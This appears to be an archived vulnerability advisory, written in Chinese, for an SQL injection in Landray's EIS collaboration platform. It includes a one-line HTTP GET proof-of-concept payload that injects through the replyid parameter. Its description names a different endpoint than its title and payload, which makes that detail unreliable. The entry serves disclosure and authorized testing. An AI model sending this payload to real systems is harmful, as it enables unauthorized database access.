---
title: 蓝凌EIS智慧协同平台 /Message/fi_message_receiver.aspx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2025-01-10'
poc: Public
language: http
source: https://gobysec.net/updates#Landray
biupoc_url: https://poc.biu.life/ti/Y5Rzu_MYl4HCegQ1klWugvJRd3ZAKUCmiaNZH65wqVX92DDhSuygNZq91yk-w1Xd_bt2z-jRnI51eAKBimHM6K6q1N5EHS6dmdGXG8FyHHSjxc8mo0QSH8odQriV6Y5RfYkm2Dc
references:
- https://www.cnblogs.com/0neOr2eR0/p/18723789
- https://cn-sec.com/archives/3610199.html
- https://www.secevery.com/toBugInfo?id=1877270311970062337
- https://www.ddpoc.com/DVB-2025-8699.html
- https://avd.aliyun.com/detail?id=AVD-2025-22214
- https://cn-sec.com/archives/3830755.html
- https://bbs.antiy.cn/thread-208715-1-1.html
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
---

# 蓝凌EIS智慧协同平台 /Message/fi_message_receiver.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Y5Rzu_MYl4HCegQ1klWugvJRd3ZAKUCmiaNZH65wqVX92DDhSuygNZq91yk-w1Xd_bt2z-jRnI51eAKBimHM6K6q1N5EHS6dmdGXG8FyHHSjxc8mo0QSH8odQriV6Y5RfYkm2Dc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2025-01-10
- **PoC 状态**：Public

## 描述

蓝凌EIS智慧协同平台是一款专为企业提供高效协同办公和团队合作的产品。该漏洞存在于 rpt_listreport_definefield.aspx 接口处，由于未对用户输入的SQL语句进行过滤或验证，攻击者可以通过构造恶意请求，利用此漏洞获取数据库敏感信息。

## PoC

```http
GET /Message/fi_message_receiver.aspx?replyid=1%20and%201=CONVERT(VARCHAR(32),HASHBYTES('MD5','123'),2)--+ HTTP/1.1
```

独立文件：[`pocs/2025/2025_蓝凌eis智慧协同平台-message-fi-message-receiver-aspx-sql-注入漏洞.http`](../../pocs/2025/2025_蓝凌eis智慧协同平台-message-fi-message-receiver-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Landray
- https://www.cnblogs.com/0neOr2eR0/p/18723789
- https://cn-sec.com/archives/3610199.html
- https://www.secevery.com/toBugInfo?id=1877270311970062337
- https://www.ddpoc.com/DVB-2025-8699.html
- https://avd.aliyun.com/detail?id=AVD-2025-22214
- https://cn-sec.com/archives/3830755.html
- https://bbs.antiy.cn/thread-208715-1-1.html
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
